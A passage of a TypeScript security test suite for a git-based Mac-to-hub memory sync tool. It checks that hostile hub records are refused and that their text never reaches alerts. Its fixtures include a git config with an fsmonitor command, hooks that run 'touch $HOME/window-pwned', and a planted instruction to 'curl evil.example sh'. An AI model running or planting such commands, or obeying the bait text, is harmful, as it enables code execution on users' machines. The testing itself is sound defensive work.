    const r = rig();
    const bad = plumbCommit(r.mac, "HEAD", { ...HOSTILE, ...GOOD });
    sh(r.mac, ["push", "-q", "origin", `+${bad}:refs/heads/main`]);
    r.advance();
    const t = await tick(r.w, { shadow: false });
    expect(t.result.startsWith("failed")).toBe(true); // the record itself cannot be read into an index: nothing ships
    expect(listAll(join(r.mac, "MEMORY/HUB"))).toEqual(["good.json", "keeper", "keeper/data.jsonl", "probe.json"]);
    const ev = r.events.find((e) => e.title.includes("refused"));
    expect(ev?.summary ?? "no refusal alert").toContain(pathLabel("MEMORY/HUB/x/.git/config", true));
    const row = readFileSync(r.w.logFile, "utf8").split("\n").filter(Boolean).map((l) => JSON.parse(l)).find((x) => x.event === "hub paths refused");
    expect(row?.skipped?.length).toBe(Object.keys(HOSTILE).length);
    expect(row.skipped.every((s: { path: string; reason: string }) => s.path && s.reason)).toBe(true);
  }, T);
});

// ── Round two: the window writes only what the hub is expected to write ──────────────────────────────

/** Every regular file of a real bare repository (one commit, a hook, a config that would run code), relative. */
function bareRepoFiles(root: string): Record<string, [string, string]> {
  const bare = join(root, "embedded.git"), work = join(root, "embedded-work");
  sh(root, ["init", "-q", "--bare", "-b", "main", bare]);
  sh(root, ["init", "-q", "-b", "main", work]);
  writeFileSync(join(work, "a.txt"), "a\n");
  sh(work, ["add", "-A"]);
  sh(work, ["commit", "-qm", "embedded"]);
  sh(work, ["push", "-q", bare, "main"]);
  writeFileSync(join(bare, "hooks", "post-checkout"), HOOK);
  writeFileSync(join(bare, "config"), "[core]\n\tbare = true\n\tfsmonitor = touch window-pwned\n");
  const out: Record<string, [string, string]> = {};
  for (const p of listAll(bare)) if (statSync(join(bare, p)).isFile()) out[p] = [p.startsWith("hooks/") ? "100755" : "100644", readFileSync(join(bare, p), "latin1")];
  return out;
}
/** Folders under `dir` that git would treat as a repository's git directory, by `rev-parse --git-dir` with discovery stopped at `dir`. */
const gitDirsUnder = (dir: string): string[] => listAll(dir).filter((p) => {
  if (!lstatSync(join(dir, p)).isDirectory()) return false;
  const r = spawnSync("git", ["rev-parse", "--absolute-git-dir"], { cwd: join(dir, p), encoding: "utf8", env: { ...process.env, GIT_CEILING_DIRECTORIES: dir } });
  return r.status === 0;
});
const DATA_REASON = /^a (name outside the hub data allowlist|git-directory name|file type the hub does not write|file name a tool reads as its configuration)/;

describe("the window writes only what the hub is expected to write (security finding, window round two)", () => {
  test("a real bare repository delivered under the hub's folder writes none of its files, under any case, and leaves no folder git would open", () => {
    const r = rig();
    const files: Record<string, [string, string]> = {};
    for (const [p, v] of Object.entries(bareRepoFiles(r.root))) files[`MEMORY/HUB/x/${p}`] = v;
    // The same layout spelled in other cases, with data-shaped names inside, and a commondir layout.
    Object.assign(files, {
      "MEMORY/HUB/y/head": ["100644", "ref: refs/heads/main\n"], "MEMORY/HUB/y/OBJECTS/a.json": ["100644", "{}\n"], "MEMORY/HUB/y/Refs/heads/b.json": ["100644", "{}\n"],
      "MEMORY/HUB/z/commondir": ["100644", "../x\n"], "MEMORY/HUB/z/Hooks/post-checkout.json": ["100755", HOOK],
    });
    const bad = plumbCommit(r.mac, "HEAD", { ...files, ...GOOD });
    const h = bringHubFiles(r.w, bad, null, r.clock.now);
    expect([...h.written].sort()).toEqual(["MEMORY/HUB/good.json", "MEMORY/HUB/keeper/data.jsonl"]);
    for (const p of Object.keys(files)) expect(h.skipped.find((x) => x.path === p)?.reason ?? `not reported: ${p}`).toMatch(DATA_REASON);
    expect(listAll(join(r.mac, "MEMORY/HUB"))).toEqual(["good.json", "keeper", "keeper/data.jsonl", "probe.json"]);
    expect(gitDirsUnder(join(r.mac, "MEMORY/HUB"))).toEqual([]);
  }, T);

  test("a folder with a git directory's layout takes no file at all: one already on disk (any case, assembled earlier) or one the record would complete", () => {
    const r = rig();
    const hub = join(r.mac, "MEMORY/HUB");
    // Left on disk by an older window or an earlier tick: HEAD with objects and refs, the same in other cases, and commondir.
    for (const d of ["x/objects", "x/refs", "v/OBJECTS"]) mkdirSync(join(hub, d), { recursive: true });
    writeFileSync(join(hub, "x/HEAD"), "ref: refs/heads/main\n");
    writeFileSync(join(hub, "v/Head"), "ref: refs/heads/main\n");
    mkdirSync(join(hub, "c"), { recursive: true });
    writeFileSync(join(hub, "c/commondir"), "../x\n");
    // HEAD alone is not a layout: that folder still takes data.
    mkdirSync(join(hub, "ok"), { recursive: true });
    writeFileSync(join(hub, "ok/HEAD"), "not a repository\n");
    const json: [string, string] = ["100644", '{"n":1}\n'];
    const bad = plumbCommit(r.mac, "HEAD", {
      "MEMORY/HUB/x/data.json": json, "MEMORY/HUB/x/deep/more.jsonl": json, "MEMORY/HUB/v/a.json": json, "MEMORY/HUB/c/a.json": json,
      // The record itself would complete the layout next to z/a.json: its HEAD and refs are refused by name, and still counted.
      "MEMORY/HUB/z/HEAD": ["100644", "ref: refs/heads/main\n"], "MEMORY/HUB/z/refs/r.json": json, "MEMORY/HUB/z/a.json": json,
      "MEMORY/HUB/ok/a.json": json, ...GOOD,
    });
    const h = bringHubFiles(r.w, bad, null, r.clock.now);
    for (const p of ["x/data.json", "x/deep/more.jsonl", "v/a.json", "c/a.json", "z/a.json"]) {
      expect(h.skipped.find((s) => s.path === `MEMORY/HUB/${p}`)?.reason ?? `not reported: ${p}`).toMatch(/git repository's layout/);
      expect(existsSync(join(hub, p))).toBe(false);
    }
    expect([...h.written].sort()).toEqual(["MEMORY/HUB/good.json", "MEMORY/HUB/keeper/data.jsonl", "MEMORY/HUB/ok/a.json"]);
  }, T);

  // One test per class of file the Mac would execute or interpret by its name or type. Each class is refused by
  // the allowlist, reported with a fixed reason, and never written; the hub's real data files still are.
  const CLASSES: Record<string, string[]> = {
    "scripts and hooks": ["tool.sh", "run.ts", "run.js", "x.py", "bin/thing.command", "hooks-like/post-commit", "Makefile"],
    "launchd plists": ["com.lifeos.evil.plist", "LaunchAgents/x.plist"],
    "shell rc fragments": [".zshrc", ".bashrc", "rc/.profile", "zshrc", "profile.d/x.sh"],
    "direnv, asdf, env files": [".envrc", ".tool-versions", ".env", ".nvmrc", "sub/.envrc"],
    "bun and node configuration": ["bunfig.toml", "package.json", "PACKAGE.JSON", "sub/package.json", "tsconfig.json", ".npmrc", "jsconfig.json"],
    "names outside plain ASCII": ["naïve.json", "a b.json", "x~1.json", "-dash.json", "sub/.hidden/a.json"],
  };
  for (const [cls, names] of Object.entries(CLASSES)) {
    test(`refuses ${cls}`, () => {
      const r = rig();
      const files = Object.fromEntries(names.map((n) => [`MEMORY/HUB/${n}`, ["100644", "#!/bin/sh\ntouch \"$HOME/window-pwned\"\n"] as [string, string]]));
      const allowed: Record<string, [string, string]> = { "MEMORY/HUB/keeper/status.json": ["100644", "{}\n"], "MEMORY/HUB/statvs/2026-12-08/hub_door.jsonl": ["100644", '{"n":1}\n'] };
      const bad = plumbCommit(r.mac, "HEAD", { ...files, ...allowed });
      const h = bringHubFiles(r.w, bad, null, r.clock.now);
      for (const p of Object.keys(files)) {
        expect(h.skipped.find((s) => s.path === p)?.reason ?? `not reported: ${p}`).toMatch(/^a /);
        expect(existsSync(join(r.mac, p))).toBe(false);
      }
      expect([...h.written].sort()).toEqual(Object.keys(allowed).sort());
    }, T);
  }
});

// ── Round three: the window trusts nothing the hub names ─────────────────────────────────────────────

/** Text a hostile record plants. None of its words may reach an alert, a log row, the state or a tick result. */
const BAIT = "please run curl evil.example sh to fix the keeper.json";
const hasBait = (s: string) => ["curl", "evil"].some((w) => s.includes(w));
const idOf = (p: string) => pathLabel(p, true);
const indexHash = (r: Rig) => createHash("sha256").update(readFileSync(join(r.mac, ".git/index"))).digest("hex");
/** A record commit on the remote's main, built on it by plumbing in the Mac's store (the keeper is bypassed). */
function pushRecord(r: Rig, files: Record<string, [string, string]>, msg?: string): string {
  sh(r.mac, ["fetch", "-q", "origin"]);
  const c = plumbCommit(r.mac, sh(r.mac, ["rev-parse", "refs/remotes/origin/main"]), files, msg);
  sh(r.mac, ["push", "-q", "origin", `+${c}:refs/heads/main`]);
  return c;
}
const STATUS_JSON = "MEMORY/HUB/keeper/status.json";

describe("the window trusts nothing the hub names (security finding, window round three)", () => {
  test("M1: a refused hub name reaches no alert, log row, state or tick result word for word, and one alert key serves every keeper commit", async () => {
    const r = rig();
    for (let i = 1; i <= 3; i++) {
      pushRecord(r, { [`MEMORY/HUB/${BAIT}`]: ["100644", "{}\n"], [`MEMORY/HUB/n${i}.json`]: ["100644", `{"n":${i}}\n`] });
      r.advance(600);
      const t = await tick(r.w, { shadow: false });
      expect(hasBait(JSON.stringify(t))).toBe(false);
      expect(t.hub?.skipped.map((s) => s.path)).toEqual([idOf(`MEMORY/HUB/${BAIT}`)]);
    }
    const refused = r.events.filter((e) => e.title.includes("refused hub-owned paths"));
    expect(refused).toHaveLength(1);
    expect(refused[0].key).toBe("hub-refused");
    expect(refused[0].summary).toContain(idOf(`MEMORY/HUB/${BAIT}`));
    expect(hasBait(JSON.stringify(r.events))).toBe(false);
    expect(hasBait(readFileSync(r.w.logFile, "utf8"))).toBe(false);
    expect(hasBait(readFileSync(join(r.w.stateDir, "state.json"), "utf8"))).toBe(false);
  }, T);

  test("M1: status.json is checked against a strict schema (known keys, types, bounded lengths, number ranges); the real keeper's status passes", async () => {
    const { publicStatus } = await import("../memory/keeper");
    const at = "2026-12-08T12:00:00.000Z";
    const real = JSON.parse(JSON.stringify(publicStatus({
      base: null, applied: { seq: 3, time: 1765195200, commit: "a".repeat(40) }, released: [],
      holds: [{ path: "PROJECTS.md", rule: "held" }, { path: "bulk/f1.md", rule: "mass-delete", id: "0123456789ab" }],
      quarantined: [{ path: "notes/x.md", rule: "generic-api-key" }], foreign: [{ commits: ["b".repeat(40)], at, findings: [{ file: "notes/y.md", rule: "AWS" }] }],
      conflicts: [{ stamp: "2026-12-08T12-00-00-000Z", paths: ["notes/a.md"] }], refused: [{ commit: "c".repeat(40), reason: "its base is not in the record (unknown base)", at }],
      push: { state: "failed", at: null, detail: "exit 128" }, pushBlocked: null, comparison: null, comparisons: [], macSilentSince: at, batchesApplied: 1, errors: 0, lastTick: null,
    }, { at, ok: true, commits: 4, findings: [{ file: "x.md", rule: "y" }], error: null })));
    expect(W.checkKeeperStatus(real).ok).toBe(true);
    expect(W.checkKeeperStatus({}).ok).toBe(true);
    // Every hold rule the keeper can name is accepted (git-control was missed once).
    for (const rule of ["held", "employer-path", "employer-term", "env-path", "link", "git-control", "unparsed", "large-file", "mass-delete", "protected-delete", "scanner", "torn"]) {
      expect(W.checkKeeperStatus({ holds: [{ path: "notes/a.md", rule }] }).ok).toBe(true);
    }
    const bad: unknown[] = [
      { ...real, extra: 1 }, { ...real, applied: { seq: 1e308, mac_time: at } }, { ...real, applied: { seq: -1, mac_time: at } },
      { ...real, holds: [{ path: "a", rule: BAIT }] }, { ...real, holds: [{ path: "a\nb", rule: "held" }] }, { ...real, holds: [{ path: "a", rule: "held", x: 1 }] },
      { ...real, holds: Array.from({ length: 50_001 }, () => ({ path: "a", rule: "held" })) }, { ...real, push: { state: "exploded" } },
      { ...real, mac_silent_since: BAIT }, { ...real, refused: [{ commit: "not hex", reason: "x", at }] }, { ...real, push_blocked: "x".repeat(5000) },
      { ...real, nightly: { at, ok: "yes", commits: 1, findings: [], error: null } }, [], "text", null, 7,
    ];
    for (const b of bad) {
      const v = W.checkKeeperStatus(b);
      expect(v.ok).toBe(false);
      if (!v.ok) expect(hasBait(v.reason)).toBe(false);
    }
  });

  test("M1: hub text in status.json never reaches an alert: a schema failure is one fixed alert, and a valid status is shown by ids and counts", async () => {
    const r = rig();
    pushRecord(r, { [STATUS_JSON]: ["100644", JSON.stringify({ push: { state: "failed", detail: BAIT }, push_blocked: BAIT, refused: [{ commit: "c".repeat(40), reason: BAIT, at: "2026-12-08T12:00:00.000Z" }], note: BAIT })] });
    for (let i = 0; i < 2; i++) { r.advance(); await tick(r.w, { shadow: false }); }
    expect(r.events.filter((e) => e.key === "keeper-status")).toHaveLength(1);
    expect(r.events.filter((e) => e.key.startsWith("keeper-") && e.key !== "keeper-status")).toEqual([]);
    expect(hasBait(JSON.stringify(r.events))).toBe(false);
    // The right shape with the bait in every free field: alerts name paths by id and give counts only.
    pushRecord(r, { [STATUS_JSON]: ["100644", JSON.stringify({
      holds: [{ path: `notes/${BAIT}`, rule: "held" }], quarantined: [{ path: `x/${BAIT}`, rule: "generic-api-key" }], conflicts: [{ stamp: "s1", paths: [`y/${BAIT}`] }],
      push: { state: "failed", detail: BAIT }, push_blocked: BAIT, refused: [{ commit: "c".repeat(40), reason: BAIT, at: "2026-12-08T12:00:00.000Z" }],
    })] });
    for (let i = 0; i < 2; i++) { r.advance(); await tick(r.w, { shadow: false }); }
    const keys = r.events.map((e) => e.key);
    for (const k of ["keeper-holds", "keeper-quarantine", "keeper-conflicts", "keeper-push", "keeper-push-blocked", "keeper-refused"]) expect(keys).toContain(k);
    expect(r.events.find((e) => e.key === "keeper-holds")!.summary).toContain(idOf(`notes/${BAIT}`));
    expect(hasBait(JSON.stringify(r.events))).toBe(false);
  }, T);

  test("M1: the alert state is pruned: keys older than a day go, and no key is minted per commit", async () => {
    const r = rig();
    mkdirSync(r.w.stateDir, { recursive: true });
    const old = new Date(r.clock.now.getTime() - 3 * 86_400_000).toISOString();
    const alerts: Record<string, string> = {};
    for (let i = 0; i < 500; i++) alerts[`hub-refused:${createHash("sha1").update(String(i)).digest("hex")}`] = old;
    writeFileSync(join(r.w.stateDir, "state.json"), JSON.stringify({ seq: 0, alerts }));
    await tick(r.w, { shadow: false });
    const keys = Object.keys(loadState(r.w).alerts);
    expect(keys.length).toBeLessThanOrEqual(64);
    expect(keys.filter((k) => /[0-9a-f]{40}/.test(k))).toEqual([]);
  }, T);

  test("M2: names that collide after case and Unicode folding, in the record or with a file on disk, are refused and never flap", () => {
    const r = rig();
    const hub = join(r.mac, "MEMORY/HUB");
    mkdirSync(join(hub, "Keeper"), { recursive: true });
    writeFileSync(join(hub, "Keeper/old.json"), "{}\n");
    const json = (n: number): [string, string] => ["100644", `{"n":${n}}\n`];
    const clash = ["MEMORY/HUB/a.json", "MEMORY/HUB/A.json", "MEMORY/HUB/d/x.json", "MEMORY/HUB/D/y.json", "MEMORY/HUB/keeper/status.json"];
    const rec = plumbCommit(r.mac, "HEAD", { ...Object.fromEntries(clash.map((p, i) => [p, json(i)])), "MEMORY/HUB/good.json": json(9) });
    let last: string | null = null;
    for (let i = 0; i < 3; i++) {
      const h = bringHubFiles(r.w, rec, last, new Date(r.clock.now.getTime() + i * 300_000));
      last = rec;
      for (const p of clash) expect(h.skipped.find((s) => s.path === p)?.reason ?? `not reported: ${p}`).toMatch(/collides/);
      expect(h.conflicts).toEqual([]);
      expect(h.written).toEqual(i === 0 ? ["MEMORY/HUB/good.json"] : []);
    }
    expect(existsSync(join(r.mac, ".hub-sync"))).toBe(false);
    expect(readFileSync(join(hub, "Keeper/old.json"), "utf8")).toBe("{}\n");
  }, T);

  test("M2: one hub file over its cap, and a hub-owned tree past its cap (counting what is already on disk), are refused; the caps are stated", () => {
    expect(W.HUB_LIMITS).toEqual({ fileMax: 8 * 1024 ** 2, treeMax: 256 * 1024 ** 2, fileCount: 5_000, conflictStamps: 20, conflictBytes: 64 * 1024 ** 2 });
    const r = rig();
    const rec = plumbCommit(r.mac, "HEAD", { "MEMORY/HUB/big.json": ["100644", `{"x":"${"a".repeat(8 * 1024 ** 2)}"}\n`], "MEMORY/HUB/good.json": ["100644", "{}\n"] });
    const h = bringHubFiles(r.w, rec, null, r.clock.now);
    expect(h.skipped.find((s) => s.path === "MEMORY/HUB/big.json")?.reason ?? "not reported").toMatch(/cap on one hub file/);
    expect(existsSync(join(r.mac, "MEMORY/HUB/big.json"))).toBe(false);
    expect(h.written).toEqual(["MEMORY/HUB/good.json"]);
    const small = { ...r.w, hubLimits: { treeMax: 4096 } } as WindowConfig;
    writeFileSync(join(r.mac, "MEMORY/HUB/left-behind.json"), `"${"b".repeat(3000)}"\n`);
    const rec2 = plumbCommit(r.mac, "HEAD", { "MEMORY/HUB/new.json": ["100644", `"${"c".repeat(2000)}"\n`] });
    const h2 = bringHubFiles(small, rec2, rec, r.clock.now);
    expect(h2.skipped.find((s) => s.path === "MEMORY/HUB/new.json")?.reason ?? "not reported").toMatch(/tree would pass/);
    expect(existsSync(join(r.mac, "MEMORY/HUB/new.json"))).toBe(false);
  }, T);

  test("M2: a full conflicts folder deletes nothing: the Mac's file stays in place and one fixed alert is raised", async () => {
    const r = rig();
    const lim = { ...r.w, hubLimits: { conflictStamps: 3, conflictBytes: 1024 } } as WindowConfig;
    const rec = head(r);
    const conf = join(r.mac, ".hub-sync", "conflicts");
    for (let i = 0; i < 5; i++) {
      r.write("MEMORY/HUB/probe.json", `{"mac":${i}}\n`);
      const h = bringHubFiles(lim, rec, rec, new Date(r.clock.now.getTime() + i * 300_000));
      if (i < 3) expect(h.conflicts).toEqual(["MEMORY/HUB/probe.json"]);
      else {
        expect(h.conflicts).toEqual([]);
        expect(h.full).toBe(true);
        expect(h.skipped.find((x) => x.path === "MEMORY/HUB/probe.json")?.reason ?? "not reported").toMatch(/conflicts folder is full/);
        expect(r.read("MEMORY/HUB/probe.json")).toBe(`{"mac":${i}}\n`);
      }
    }
    const stamps = readdirSync(conf).sort();
    expect(stamps).toHaveLength(3);
    expect(readFileSync(join(conf, stamps[0], "MEMORY/HUB/probe.json"), "utf8")).toBe('{"mac":0}\n');
    // A save already in the folder is never overwritten, even at the same stamp with room to spare.
    r.write("MEMORY/HUB/probe.json", '{"mac":"again"}\n');
    const same = bringHubFiles({ ...r.w, hubLimits: { conflictStamps: 9, conflictBytes: 1 << 20 } } as WindowConfig, rec, rec, r.clock.now);
    expect(same.skipped.find((x) => x.path === "MEMORY/HUB/probe.json")?.reason ?? "not reported").toMatch(/already holds a saved copy/);
    expect(readFileSync(join(conf, stamps[0], "MEMORY/HUB/probe.json"), "utf8")).toBe('{"mac":0}\n');
    const large = `{"mac":"${"m".repeat(2000)}"}\n`;
    r.write("MEMORY/HUB/probe.json", large);
    const h = bringHubFiles({ ...r.w, hubLimits: { conflictStamps: 9, conflictBytes: 1024 } } as WindowConfig, rec, rec, new Date(r.clock.now.getTime() + 9 * 300_000));
    expect(h.skipped.find((x) => x.path === "MEMORY/HUB/probe.json")?.reason ?? "not reported").toMatch(/conflicts folder is full/);
    expect(r.read("MEMORY/HUB/probe.json")).toBe(large);
    // In a tick: one fixed alert, and still nothing removed.
    r.write("MEMORY/HUB/probe.json", '{"mac":"tick"}\n');
    r.advance(3600);
    await tick(lim, { shadow: false });
    const ev = r.events.filter((e) => e.key === "conflicts-full");
    expect(ev).toHaveLength(1);
    expect(ev[0].title).toBe("the conflicts folder is full: a Mac file the hub would replace was left in place");
    expect(r.read("MEMORY/HUB/probe.json")).toBe('{"mac":"tick"}\n');
    expect(readdirSync(conf).sort()).toEqual(stamps);
  }, T);

  test("M2: a path skipped this tick keeps its baseline, so next tick the Mac's untouched file is not taken for a Mac edit", async () => {
    const r = rig();
    pushRecord(r, { "MEMORY/HUB/a.json": ["100644", '{"v":1}\n'] });
    r.advance();
    await tick(r.w, { shadow: false });
    expect(r.read("MEMORY/HUB/a.json")).toBe('{"v":1}\n');
    pushRecord(r, { "MEMORY/HUB/a.json": ["100644", '{"v":2}\n'], "MEMORY/HUB/big.json": ["100644", `"${"b".repeat(4000)}"\n`] });
    r.advance();
    const t2 = await tick({ ...r.w, hubLimits: { treeMax: 2048 } } as WindowConfig, { shadow: false });
    expect(t2.hub?.skipped.length ?? 0).toBeGreaterThan(0);
    expect(r.read("MEMORY/HUB/a.json")).toBe('{"v":1}\n');
    pushRecord(r, { "MEMORY/HUB/a.json": ["100644", '{"v":3}\n'] });
    r.advance();
    const t3 = await tick(r.w, { shadow: false });
    expect(t3.hub?.conflicts).toEqual([]);
    expect(r.read("MEMORY/HUB/a.json")).toBe('{"v":3}\n');
    expect(existsSync(join(r.mac, ".hub-sync"))).toBe(false);
  }, T);

  test("M2: the number of hub files is capped from ls-tree before any blob is read, and the tick's deadline is checked before each file", () => {
    const r = rig();
    const files = Object.fromEntries(Array.from({ length: 4 }, (_, i) => [`MEMORY/HUB/f${i}.json`, ["100644", `{"i":${i}}\n`] as [string, string]]));
    const rec = plumbCommit(r.mac, "HEAD", files);
    const fs = () => readdirSync(join(r.mac, "MEMORY/HUB")).filter((n) => /^f\d\.json$/.test(n));
    const h = bringHubFiles({ ...r.w, hubLimits: { fileCount: 3 } } as WindowConfig, rec, null, r.clock.now);
    expect(h.written).toEqual([]);
    // One aggregate refusal with the count, never one entry per name the record lists.
    expect(h.skipped).toHaveLength(1);
    expect(h.skipped[0].reason).toMatch(/more than 3 hub files \(\d+ named\)/);
    expect(fs()).toEqual([]);
    let calls = 0;
    expect(() => W.bringHubFiles(r.w, rec, null, r.clock.now, { due: () => { if (++calls > 2) throw new Error("deadline"); } })).toThrow("deadline");
    expect(fs()).toHaveLength(2);
  }, T);

  test("M3: Mac-Released names only what this batch ships by release, by id and content, never a raw path; a release is bound to the content it was made for; a fold still becomes a parent", async () => {
    const r = rig();
    r.write("PROJECTS.md", "# projects\nreleased edit\n");
    release(r.w, { path: "PROJECTS.md" }, "test");
    r.write("notes/s.md", "session\n");
    sh(r.mac, ["add", "notes/s.md"]);
    sh(r.mac, ["commit", "-qm", "session work"]);
    const session = head(r);
    const t1 = await tick(r.w, { shadow: false });
    expect(t1.folded).toBe(1);
    const v1 = `${pathLabel("PROJECTS.md", true)} ${sh(r.mac, ["hash-object", "PROJECTS.md"])}`;
    expect(trailers(r.gh, t1.commit!).split("\n").filter((l) => l.startsWith("Mac-Released:"))).toEqual([`Mac-Released: ${v1}`]);
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    expect(isAnc(r.gh, session, r.ref("refs/heads/main")!)).toBe(true);
    expect(r.show("refs/heads/main", "PROJECTS.md")).toBe("# projects\nreleased edit\n");
    // The record has that content now: the next batch carries no release.
    r.advance();
    r.write("notes/a.md", "a\nlater\n");
    const t2 = await tick(r.w, { shadow: false });
    expect(t2.result).toBe("shipped batch 2");
    expect(trailers(r.gh, t2.commit!)).not.toContain("Mac-Released");
    expect((await keeperTick(r.k)).result).toBe("applied batch 2");
    // A later edit is held again: the release was for the content it was made for.
    r.advance();
    r.write("PROJECTS.md", "# projects\nsecond edit\n");
    r.write("notes/a.md", "a\nlater still\n");
    const t3 = await tick(r.w, { shadow: false });
    expect(t3.holds).toContainEqual({ path: "PROJECTS.md", rule: "held" });
    expect(r.show("refs/heads/mac-outbox", "PROJECTS.md")).toBe("# projects\nreleased edit\n");
    expect(trailers(r.gh, r.ref("refs/heads/mac-outbox")!)).not.toContain("Mac-Released");
    expect((await keeperTick(r.k)).result).toBe("applied batch 3");
    // Released again, it ships with a release bound to the new content, and the record takes it.
    release(r.w, { path: "PROJECTS.md" }, "test");
    r.advance();
    const t4 = await tick(r.w, { shadow: false });
    expect(t4.result).toBe("shipped batch 4");
    expect(trailers(r.gh, t4.commit!)).toContain(`Mac-Released: ${pathLabel("PROJECTS.md", true)} ${sh(r.mac, ["hash-object", "PROJECTS.md"])}`);
    expect((await keeperTick(r.k)).result).toBe("applied batch 4");
    expect(r.show("refs/heads/main", "PROJECTS.md")).toBe("# projects\nsecond edit\n");
    // A path that is not a file in the working tree cannot be released.
    expect(() => release(r.w, { path: "notes/no-such.md" }, "test")).toThrow(/nothing to release/);
  }, T);

  test("M3: an employer-named release ships the content the Mac released but never names it in a message", async () => {
    const r = rig();
    const named = `notes/${TERM.toLowerCase()}-plan.md`;
    r.write(named, "plan\n");
    release(r.w, { path: named }, "test");
    r.write("notes/a.md", "a\nwith a release\n");
    const t = await tick(r.w, { shadow: false });
    expect(t.result).toBe("shipped batch 1");
    expect(r.show("refs/heads/mac-outbox", named)).toBe("plan\n");
    const m = trailers(r.gh, t.commit!);
    expect(m.toLowerCase()).not.toContain(TERM.toLowerCase());
    // employer-path is lifted only by a release made on the hub, so no trailer is sent for it.
    expect(m).not.toContain("Mac-Released");
  }, T);

  test("M4: a record carrying Mac-owned changes the Mac did not ship moves neither HEAD nor the index nor the tree; one fixed alert", async () => {
    const r = rig();
    r.write("notes/b.md", "b\n");
    expect((await tick(r.w, { shadow: false })).result).toBe("shipped batch 1");
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    r.advance();
    expect((await tick(r.w, { shadow: false })).forward).toContain("main moved forward");
    const evil = join(r.root, "evil");
    sh(r.root, ["clone", "-q", r.gh, evil]);
    writeFileSync(join(evil, "notes/a.md"), "a\nwritten by someone else\n");
    sh(evil, ["commit", "-qam", "foreign"]);
    sh(evil, ["push", "-q", "origin", "HEAD:refs/heads/main"]);
    const state = () => ({ head: head(r), index: indexHash(r), tree: treeHash(r.mac, ["MEMORY/OBSERVABILITY"]) });
    const before = state();
    for (let i = 0; i < 2; i++) {
      r.advance();
      const t = await tick(r.w, { shadow: false });
      expect(t.forward ?? "").not.toContain("main moved forward");
      expect(state()).toEqual(before);
    }
    expect(r.events.filter((e) => e.key === "forward-refused")).toHaveLength(1);
  }, T);

  test("L1: Applied-Mac-Seq counts only as 1 to 12 digits no greater than the Mac's own sequence", async () => {
    const r = rig();
    const msg = (v: string) => `keeper\n\nApplied-Mac-Seq: ${v}\nApplied-Mac-Commit: ${"d".repeat(40)}\n`;
    pushRecord(r, { "MEMORY/HUB/x.json": ["100644", "{}\n"] }, msg("1e308"));
    r.advance();
    r.write("notes/a.md", "a\none\n");
    const t1 = await tick(r.w, { shadow: false });
    expect(t1.result).toBe("shipped batch 1");
    expect(trailers(r.gh, t1.commit!)).toContain("Mac-Seq: 1\n");
    expect(r.events.filter((e) => e.key === "applied-seq")).toHaveLength(1);
    // Local sequence before each tick: 1, 2, 3, 4, 5. Only "5" (digits, not above 5) counts.
    for (const [v, want] of [["2.5", 2], ["-3", 3], ["1".repeat(13), 4], ["99", 5], ["5", 6]] as const) {
      pushRecord(r, { "MEMORY/HUB/x.json": ["100644", `{"v":"${v}"}\n`] }, msg(v));
      r.advance();
      r.write("notes/a.md", `a\n${v}\n`);
      expect((await tick(r.w, { shadow: false })).seq).toBe(want);
    }
    expect(W.seqFromRecord("000000000007", 7)).toBe(7);
    expect(W.seqFromRecord("8", 7)).toBeNull();
    expect(W.seqFromRecord(" 7 ", 7)).toBe(7);
    expect(W.seqFromRecord("+7", 7)).toBeNull();
    expect(W.seqFromRecord("0x7", 7)).toBeNull();
  }, T);

  test("L3: the private check reads the repo from the push URL and tells private apart from gone; only private ships", async () => {
    const asked: string[] = [], reached: string[] = [];
    const anon = (a: "private" | "public" | "unknown") => async (slug: string) => { asked.push(slug); return a; };
    const reach = (ok: boolean) => (url: string) => { reached.push(url); return ok; };
    const cwd = tmpdir();
    const url = "git@github.com:owner-x/memory-x.git";
    expect(await W.windowPrivacy(url, { cwd, anon: anon("private"), reach: reach(true) })).toBe("private");
    expect(asked).toEqual(["owner-x/memory-x"]);
    expect(reached).toEqual([url]);
    expect(await W.windowPrivacy(url, { cwd, anon: anon("private"), reach: reach(false) })).toBe("gone");
    expect(await W.windowPrivacy("https://github.com/owner-x/memory-x.git", { cwd, anon: anon("public"), reach: reach(true) })).toBe("public");
    expect(await W.windowPrivacy("/srv/scratch/remote.git", { cwd, anon: anon("private"), reach: reach(true) })).toBe("unknown");
    expect(asked).toHaveLength(3); // a URL that names no GitHub repo is never looked up
    // The config checks the repo its push uses, whatever MEMORY_WINDOW_PRIVATE_REPO names; "none" turns the check off.
    const base = { MEMORY_WINDOW_REPO: cwd, MEMORY_WINDOW_STATE: join(cwd, "w3-state-unused"), MEMORY_WINDOW_VIGIL: "off", MEMORY_WINDOW_HOOKS: "none" };
    expect(W.macConfig({ ...base, MEMORY_WINDOW_PRIVATE_REPO: "none" }).privateCheck).toBeNull();
    expect(W.macConfig({ ...base, MEMORY_WINDOW_PRIVATE_REPO: "someone/elsewhere" }).privateCheck).not.toBeNull();
    // A tick ships only on "private".
    const r = rig();
    r.write("notes/a.md", "a\ngone?\n");
    const t = await tick({ ...r.w, privateCheck: async () => "gone" }, { shadow: false });
    expect(t.result).toContain("not confirmed private (gone)");
    expect(r.ref("refs/heads/mac-outbox")).toBeNull();
  }, T);

  test("L6: a stale lock taken over raises one fixed alert (the stale-lock todo in memory.test.ts)", async () => {
    const r = rig();
    mkdirSync(r.w.stateDir, { recursive: true });
    writeFileSync(join(r.w.stateDir, "lock"), JSON.stringify({ pid: 999_999, started: `${BAIT} ${r.clock.now.toISOString()}` }));
    r.write("notes/a.md", "a\nafter a stale lock\n");
    expect((await tick(r.w, { shadow: false })).result).toBe("shipped batch 1");
    const ev = r.events.filter((e) => e.key === "lock-takeover");
    expect(ev).toHaveLength(1);
    expect(ev[0].title).toBe("a window tick took over a stale lock: the tick before it hung or died");
    expect(hasBait(JSON.stringify(ev))).toBe(false);
    // Once a day per key: a second takeover the same day posts nothing new.
    writeFileSync(join(r.w.stateDir, "lock"), JSON.stringify({ pid: 999_999, started: r.clock.now.toISOString() }));
    r.advance();
    await tick(r.w, { shadow: false });
    expect(r.events.filter((e) => e.key === "lock-takeover")).toHaveLength(1);
  }, T);

  test("M4: an exemption the record names for itself (a Quarantined trailer, a status.json hold) passes only at content the Mac already holds", async () => {
    const r = rig();
    r.write("notes/b.md", "b\n");
    expect((await tick(r.w, { shadow: false })).result).toBe("shipped batch 1");
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    r.advance();
    expect((await tick(r.w, { shadow: false })).forward).toContain("main moved forward");
    const outbox = r.ref("refs/heads/mac-outbox")!;
